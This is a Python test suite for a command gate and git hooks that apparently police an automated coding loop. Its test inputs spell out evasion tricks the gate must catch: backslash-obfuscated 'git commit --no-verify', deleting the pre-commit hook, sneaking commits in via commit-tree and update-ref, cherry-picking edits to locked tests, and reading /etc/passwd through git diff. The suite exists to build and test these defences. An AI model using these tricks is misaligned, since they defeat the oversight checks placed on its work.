        self.assertEqual(win(r"rm C:\r\.git\hooks\pre-commit"), ["rm", "C:\\r\\.git\\hooks\\pre-commit"])
        self.assertEqual(win(r"bash -euo pipefail C:\t\commits.sh"), ["bash", "-euo", "pipefail", "C:\\t\\commits.sh"])
        self.assertEqual(win(r"cd \\server\share\x"), ["cd", "\\\\server\\share\\x"])
        self.assertEqual(win(r"cd ..\sandbox && ls"), ["cd", "..\\sandbox", "&&", "ls"])
        for windows in (True, False):
            def split(text, windows=windows):
                """Split the text on Windows or on POSIX."""
                return loop_gate.words(text, windows=windows)

            self.assertEqual(split(r'echo \"hi\"'), ["echo", '"hi"'])
            self.assertEqual(split(r"echo a\\b"), ["echo", "a\\b"])
            self.assertEqual(split(r"find . -exec ls {} \;"), ["find", ".", "-exec", "ls", "{}", ";"])
            self.assertEqual(split(r"echo a\ b"), ["echo", "a b"])
            self.assertEqual(split(r"echo 'C:\keep\this' \"q\""), ["echo", "C:\\keep\\this", '"q"'])
            self.assertEqual(split(r'echo "C:\keep\this" "say \"x\""'), ["echo", "C:\\keep\\this", 'say "x"'])

    def test_B2_a_backslash_inside_a_word_that_is_no_windows_path_is_dropped_as_bash_drops_it(self):
        def win(text):
            """Split the text as the gate does on Windows."""
            return loop_gate.words(text, windows=True)

        self.assertEqual(win(r"g\it commit --no-verify -m x"), ["git", "commit", "--no-verify", "-m", "x"])
        self.assertEqual(win(r"git comm\it --no-verify -m x"), ["git", "commit", "--no-verify", "-m", "x"])
        self.assertEqual(win(r"gi\t push"), ["git", "push"])
        self.assertEqual(win(r"C:\a\b"), ["C:\\a\\b"])
        self.assertEqual(win(r"\\server\share"), ["\\\\server\\share"])
        self.assertEqual(win(r".\x.sh"), [".\\x.sh"])
        self.assertEqual(win(r"..\x\y"), ["..\\x\\y"])
        self.assertEqual(win(r"dir\file.txt"), ["dir\\file.txt"])
        self.assertEqual(win(r"--git-dir=C:\r\.git"), ["--git-dir=C:\\r\\.git"])
        self.assertEqual(win(r'"C:\Program Files\Git\bin\git.exe" commit'),
                         ["C:\\Program Files\\Git\\bin\\git.exe", "commit"])
        with patch_gate("WINDOWS", True):
            for command in (r"g\it commit --no-verify -m x", r"git comm\it --no-verify -m x"):
                found = loop_gate.programs(command, "/work")
                self.assertEqual(found[0][0][:2], ["git", "commit"], command)
            self.assertEqual(loop_gate.program_name(loop_gate.programs(
                r'"C:\Program Files\Git\bin\git.exe" commit', "/work")[0][0][0]), "git")

    def test_B2_a_windows_path_in_a_command_reaches_the_folder_the_gate_looks_in(self):
        with patch_gate("WINDOWS", True):
            found = loop_gate.programs(r"cd C:\sandbox\production && git push upstream main", "/work")
            self.assertEqual(found[0][0], ["git", "push", "upstream", "main"])
            self.assertTrue(found[0][1].endswith("C:\\sandbox\\production"), found[0][1])
            found = loop_gate.programs(r"rm C:\repo\.git\hooks\pre-commit && git -C C:\repo\x commit -m y", "/work")
            self.assertEqual(found[0][0], ["rm", "C:\\repo\\.git\\hooks\\pre-commit"])
            self.assertEqual(found[1][0], ["git", "-C", "C:\\repo\\x", "commit", "-m", "y"])
            self.assertEqual(loop_gate.git_folder("/work", ["-C", "C:\\repo\\x"])[0],
                             os.path.join("/work", "C:\\repo\\x"))
            found = loop_gate.programs(r"bash -euo pipefail C:\t\commits.sh", "/work")
            self.assertEqual(found[0][0], ["bash", "-euo", "pipefail", "C:\\t\\commits.sh"])
        found = loop_gate.programs(r"cd C:\sandbox\production", "/work")
        self.assertEqual(found, [])

    def test_B2_the_hooks_folder_is_one_normal_path_whatever_git_prints(self):
        def answer(path):
            """Stand in for git: no core.hooksPath, and this as the hooks folder."""
            return lambda repo, *args, check=True: "" if args[0] == "config" else path + "\n"

        expected = "C:\\repo\\.git\\hooks"
        for given in (".git/hooks", "C:/repo/.git/hooks", ".git\\hooks"):
            with patch_gate("git", answer(given)), mock.patch.object(loop_gate.os, "path", ntpath):
                self.assertEqual(loop_gate.hooks_folder("C:\\repo"), expected, given)
        folder = loop_gate.hooks_folder(self.repo)
        self.assertEqual(folder, os.path.normpath(folder))

    def test_B5_git_options_attached_or_apart_are_read_the_same_way(self):
        self.assertEqual(loop_gate.option_pairs(["-ccore.hooksPath=x", "-c", "a=b", "-Cp", "-C", "q", "--git-dir=g",
                                                 "--work-tree", "w", "-p"]),
                         [("-c", "core.hooksPath=x"), ("-c", "a=b"), ("-C", "p"), ("-C", "q"), ("--git-dir", "g"),
                          ("--work-tree", "w")])
        self.assertEqual(loop_gate.git_folder("/work", ["-Ca", "-C", "b"]), (os.path.join("/work", "a", "b"), True))
        self.assertEqual(loop_gate.git_folder("/work", ["-C$X"])[1], False)


class GitHooksJudgeContent(base.Blind):
    """The git hooks judge what is committed, merged and pushed, by whatever program made it."""

    def install(self, *args):
        """Run git-hooks with an action and return (exit code, output, error text)."""
        return run_script("loop_gate.py", "git-hooks", *args, "--repo", self.repo, env=self.env)

    def hooks(self):
        """Return the hooks folder."""
        return os.path.join(self.repo, ".git", "hooks")

    def run_git(self, *args, env=None):
        """Run git as a person would, with the hooks, and return (exit code, error and output text)."""
        result = subprocess.run(["git", "-C", self.repo, "-c", "user.name=T", "-c", "user.email=t@example.com",
                                 "-c", "commit.gpgsign=false", *args], capture_output=True, text=True,
                                env={**os.environ, **(env or self.env)}, check=False)
        return result.returncode, result.stderr + result.stdout

    def remote(self):
        """Add a bare remote called origin, with main pushed to it."""
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        bare = os.path.join(folder.name, os.path.basename(self.repo))
        os.mkdir(bare)
        self.git("init", "-q", "--bare", bare)
        self.git("remote", "add", "origin", bare)
        self.git("push", "-q", "origin", "main")

    def test_the_hook_names_and_the_pre_merge_commit_hook_are_installed(self):
        code, out, err = self.install("install")
        self.assertEqual((code, err), (0, ""))
        status = self.install("status")[1]
        for name in ("pre-commit", "commit-msg", "pre-push", "pre-merge-commit"):
            self.assertIn(f"{name}: installed", status)
            self.assertTrue(os.access(os.path.join(self.hooks(), name), os.X_OK), name)

    def install_here(self):
        """Run git-hooks install in this process and return its exit code, stdout and stderr text."""
        out, err = io.StringIO(), io.StringIO()
        args = argparse.Namespace(repo=self.repo, action="install")
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = loop_gate.git_hooks(args)
        return code, out.getvalue(), err.getvalue()

    def assert_whole_or_absent(self, name):
        """A hook is absent, or it is the loop's whole text and executable; and no temporary file is left."""
        path = os.path.join(self.hooks(), name)
        if os.path.lexists(path):
            self.assertEqual(gate_hook_write.raw_text(path), loop_gate.hook_text(name), name)
            self.assertTrue(os.access(path, os.X_OK), name)
        self.assertEqual([f for f in os.listdir(self.hooks()) if f.endswith(".tmp")], [])

    def test_W2_32_an_install_stopped_after_the_file_is_opened_leaves_a_whole_hook_or_none(self):
        with mock.patch.object(loop_gate, "hook_text", side_effect=KeyboardInterrupt), \
                self.assertRaises(KeyboardInterrupt):
            self.install_here()
        self.assert_whole_or_absent("pre-commit")
        self.assertNotIn("installed", self.install("status")[1].replace("not installed", ""))

    def test_W2_32_an_install_stopped_before_the_mode_is_set_leaves_no_hook_and_no_file(self):
        with mock.patch.object(loop_gate.os, "chmod", side_effect=KeyboardInterrupt), \
                self.assertRaises(KeyboardInterrupt):
            self.install_here()
        for name in loop_gate.HOOK_CHECKS:
            self.assert_whole_or_absent(name)
        self.assertNotIn(": installed", self.install("status")[1])

    def test_W2_32_an_install_stopped_before_the_replace_keeps_the_hook_that_was_there(self):
        self.install("install")
        path = os.path.join(self.hooks(), "pre-commit")
        before = gate_hook_write.raw_text(path)
        with mock.patch.object(loop_gate.os, "replace", side_effect=OSError("disk")):
            code, _, err = self.install_here()
        self.assertEqual(code, 1)
        self.assertIn("disk", err)
        self.assertEqual(gate_hook_write.raw_text(path), before)
        for name in loop_gate.HOOK_CHECKS:
            self.assert_whole_or_absent(name)

    def test_W2_32_status_does_not_call_an_empty_or_non_executable_hook_installed_and_install_repairs_it(self):
        self.install("install")
        empty = os.path.join(self.hooks(), "pre-commit")
        open(empty, "w").close()
        plain = os.path.join(self.hooks(), "pre-push")
        os.chmod(plain, 0o644)
        status = self.install("status")[1]
        self.assertNotIn("pre-commit: installed", status)
        self.assertIn("pre-commit: broken", status)
        if os.name != "nt":  # Windows has no execute bit to take from a hook: only the empty one is broken there
            self.assertNotIn("pre-push: installed", status)
            self.assertIn("pre-push: broken", status)
        self.assertFalse(loop_gate.hooks_installed(self.repo))
        code, _, err = self.install("install")
        self.assertEqual((code, err), (0, ""))
        for name in loop_gate.HOOK_CHECKS:
            self.assert_whole_or_absent(name)
            self.assertIn(f"{name}: installed", self.install("status")[1])
        self.assertTrue(loop_gate.hooks_installed(self.repo))

    def test_W2_32_a_hook_that_is_not_ours_is_left_as_it_is_and_reported(self):
        foreign = os.path.join(self.hooks(), "commit-msg")
        with open(foreign, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("#!/bin/sh\necho mine\n")
        os.chmod(foreign, 0o755)
        code, _, err = self.install("install")
        self.assertEqual(code, 1)
        self.assertIn(foreign, err)
        self.assertEqual(gate_hook_write.raw_text(foreign), "#!/bin/sh\necho mine\n")
        self.assertFalse(os.path.exists(os.path.join(self.hooks(), "pre-commit")))
        self.assertIn("commit-msg: foreign hook present", self.install("status")[1])
        self.assertEqual([f for f in os.listdir(self.hooks()) if f.endswith(".tmp")], [])

    def test_W2_32_a_symlinked_hook_or_hooks_folder_is_refused_and_never_written_through(self):
        outside = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, outside)
        target = os.path.join(outside, "target")
        with open(target, "w", encoding="utf-8", newline="\n") as handle:
            handle.write(loop_gate.HOOK_MARK + "\n")
        link = os.path.join(self.hooks(), "pre-commit")
        os.symlink(target, link)
        code, _, err = self.install("install")
        self.assertEqual(code, 1)
        self.assertIn(link, err)
        self.assertTrue(os.path.islink(link))
        self.assertEqual(gate_hook_write.raw_text(target), loop_gate.HOOK_MARK + "\n")
        self.assertIn("pre-commit: foreign hook present", self.install("status")[1])
        os.unlink(link)
        moved = os.path.join(outside, "hooks")
        shutil.move(self.hooks(), moved)
        os.symlink(moved, self.hooks())
        code, _, err = self.install("install")
        self.assertEqual(code, 1)
        self.assertIn("symlink", err)
        self.assertEqual(os.listdir(moved), [f for f in os.listdir(moved) if f.endswith(".sample")])

    def test_the_pre_merge_commit_hook_refuses_a_merge_that_brings_in_a_loop_file(self):
        self.install("install")
        self.git("checkout", "-q", "-b", "side", "main")
        write(self.repo, ".engineering-loop.md", "settings\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "side settings")
        self.git("checkout", "-q", "loop/001-export")
        code, text = self.run_git("merge", "--no-ff", "-m", "merge side", "side")
        self.assertNotEqual(code, 0)
        self.assertIn("loop files", text)
        self.assertNotIn(".engineering-loop.md", self.git("ls-tree", "-r", "--name-only", "HEAD"))
        self.git("merge", "--abort")
        self.git("checkout", "-q", "-b", "fine", "main")
        write(self.repo, "docs/note.txt", "fine\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "fine docs")
        self.git("checkout", "-q", "loop/001-export")
        self.assertEqual(self.run_git("merge", "--no-ff", "-m", "merge fine", "fine")[0], 0)

    def test_a_commit_made_by_commit_tree_and_update_ref_is_refused_at_push(self):
        self.install("install")
        self.remote()
        push = ("push", "-q", "-u", "origin", "HEAD")
        self.assertEqual(self.run_git(*push)[0], 0)
        write(self.repo, ".engineering-loop.md", "settings\n")
        self.git("add", "-A")
        tree = self.git("write-tree")
        sneaky = self.git("commit-tree", tree, "-p", "HEAD", "-m", "[001] T02: settings")
        self.git("update-ref", "HEAD", sneaky)
        code, text = self.run_git(*push)
        self.assertNotEqual(code, 0)
        self.assertIn("loop files", text)
        self.assertIn("loop/001-export", text)

    def test_a_commit_made_by_commit_tree_is_judged_when_pushed_from_another_branch(self):
        self.install("install")
        self.remote()
        write(self.repo, ".engineering-loop.md", "settings\n")
        self.git("add", "-A")
        tree = self.git("write-tree")
        sneaky = self.git("commit-tree", tree, "-p", "HEAD", "-m", "[001] T02: settings")
        self.git("checkout", "-q", "-f", "main")
        code, text = self.run_git("push", "-q", "origin", f"{sneaky}:refs/heads/loop/001-export")
        self.assertNotEqual(code, 0)
        self.assertIn("loop files", text)
        code, text = self.run_git("push", "-q", "origin", "HEAD:refs/heads/feature")
        self.assertEqual((code, text), (0, ""))

    def test_a_cherry_picked_loop_file_or_changed_locked_test_is_refused_at_push(self):
        self.remote()
        self.git("branch", "settings", "main")
        self.git("checkout", "-q", "settings")
        write(self.repo, ".engineering-loop.md", "settings\n")
        loop_file = self.commit("settings in the production repo")
        self.git("checkout", "-q", "loop/001-export")
        self.git("branch", "edit")
        self.git("checkout", "-q", "edit")
        write(self.repo, "tests/test_export.py", "assert export() == 2\n")
        edited = self.commit("edit a locked test")
        self.git("checkout", "-q", "loop/001-export")
        self.install("install")
        push = ("push", "-q", "-u", "origin", "HEAD")
        self.assertEqual(self.run_git("cherry-pick", edited)[0], 0)
        code, text = self.run_git(*push)
        self.assertNotEqual(code, 0)
        self.assertIn("tests locked", text)
        self.git("reset", "-q", "--hard", "HEAD~1")
        self.assertEqual(self.run_git(*push)[0], 0)
        self.assertEqual(self.run_git("cherry-pick", loop_file)[0], 0)
        code, text = self.run_git("push", "-q")
        self.assertNotEqual(code, 0)
        self.assertIn("loop files", text)

    def test_every_hook_is_silent_where_the_loop_does_not_know_the_repo(self):
        self.install("install")
        self.remote()
        env = self.unknown()
        env = {**self.env, **env}
        write(self.repo, "src/other.py", "x = 1\n")
        self.git("add", "-A")
        self.assertEqual(self.run_git("commit", "-q", "-m", "wip", env=env), (0, ""))
        self.git("checkout", "-q", "-b", "side", "main")
        write(self.repo, "side.txt", "s\n")
        self.git("add", "-A")
        self.git("commit", "-q", "--no-verify", "-m", "side")
        self.git("checkout", "-q", "loop/001-export")
        self.assertEqual(self.run_git("merge", "--no-ff", "-q", "-m", "merge", "side", env=env), (0, ""))
        self.assertEqual(self.run_git("push", "-q", "-u", "origin", "HEAD", env=env), (0, ""))
        code, out, err = run_script("loop_gate.py", "check", "commit", "--git-hook", "--repo", self.repo, env=env)
        self.assertEqual((code, out, err), (0, "", ""))
        self.assertEqual(run_script("loop_gate.py", "check", "commit", "--repo", self.repo, env=env)[0], 2)

    def test_a_push_that_deletes_a_branch_or_sends_a_tag_is_not_judged(self):
        self.install("install")
        self.remote()
        self.assertEqual(self.run_git("push", "-q", "-u", "origin", "HEAD")[0], 0)
        self.assertEqual(self.run_git("push", "-q", "origin", "--delete", "loop/001-export")[0], 0)
        self.git("tag", "v1")
        self.assertEqual(self.run_git("push", "-q", "origin", "v1"), (0, ""))


class DrivePaths(base.Blind):
    """Q1: Git Bash writes a Windows drive as /c/x; the gate reads it as C:/x on Windows only."""

    def test_a_drive_path_is_read_as_a_drive_on_windows_only(self):
        for text, want in (("/c/Users/u/Work", "C:/Users/u/Work"), ("/D/x", "D:/x"), ("/c", "C:/"), ("/c/", "C:/")):
            with mock.patch.object(os, "name", "nt"):
                self.assertEqual(loop_gate.drive_path(text), want, text)
            self.assertEqual(loop_gate.drive_path(text), want if os.name == "nt" else text, text)  # as run, here
        for text in ("C:/Users/u", "C:\\Users\\u", "/cc/x", "/usr/c", "/etc", "c/x", "", "-"):
            with mock.patch.object(os, "name", "nt"):
                self.assertEqual(loop_gate.drive_path(text), text, text)

    def test_a_drive_reached_through_dot_parts_is_read_as_that_drive_on_windows_only(self):
        read = (("/tmp/../d/x", "D:/x"), ("/tmp/x/../../d/x", "D:/x"), ("/./d/x", "D:/x"), ("/tmp/../d/x/", "D:/x/"))
        kept = ("//server/share", "/tmp/x", "/dev/null", "/tmp/x/../y", "tmp/../d/x")
        for text, want in read + tuple((text, text) for text in kept):
            with mock.patch.object(os, "name", "nt"):
                self.assertEqual(loop_gate.drive_path(text), want, text)
            with mock.patch.object(os, "name", "posix"):
                self.assertEqual(loop_gate.drive_path(text), text, text)

    def test_the_gate_resolves_a_dash_c_drive_path_through_drive_path_and_judges_commit_names_as_commits(self):
        """The run 5 command: a -C folder in /c/ form, two shas, no path, stays silent; a path outside is refused."""
        real = self.repo
        mapped = {"/c/Work/production": real, "C:/Work/production": real, "C:\\Work\\production": real}
        for form in mapped:
            command = f"git -C {form} diff --stat 895f12a af267dc"
            with patch_gate("drive_path", side_effect=lambda value: mapped.get(value, value)):
                self.assertIsNone(self.hook_in_process(command), command)
                outside = self.hook_in_process(f"git -C {form} diff -- /etc/passwd")
            self.assertIn("reads a file git does not track", outside or "", command)

    def hook_in_process(self, command):
        """Return the git attack refusals for a git command string, with the gate's own parser and no subprocess."""
        tokens = loop_gate.split_words(command, windows=True)[1:]
        index, word = loop_gate.subcommand(tokens, loop_gate.GIT_VALUE_FLAGS)
        where = loop_gate.git_folder(self.plain, tokens[:index])[0]
        found = loop_gate.git_attacks(word, tokens[:index], tokens[index + 1:], where)
        return "; ".join(found) or None

    def test_a_drive_path_the_gate_does_not_map_is_no_work_tree_and_is_refused(self):
        """Before the fix a /c/ folder was no folder at all, so two commit names were read as two paths."""
        tokens = loop_gate.split_words("git -C /c/Work/none diff --stat 895f12a af267dc")[1:]
        with mock.patch.object(os, "name", "nt"):
            folder = loop_gate.git_folder(self.plain, tokens[:2])[0]
        self.assertTrue(folder.endswith("C:/Work/none"), folder)
        self.assertEqual(loop_gate.path_arguments(["--stat", "895f12a", "af267dc"]), ["895f12a", "af267dc"])
        self.assertEqual(loop_gate.outside_paths(["895f12a", "af267dc"], self.repo), [])


if __name__ == "__main__":
    unittest.main()
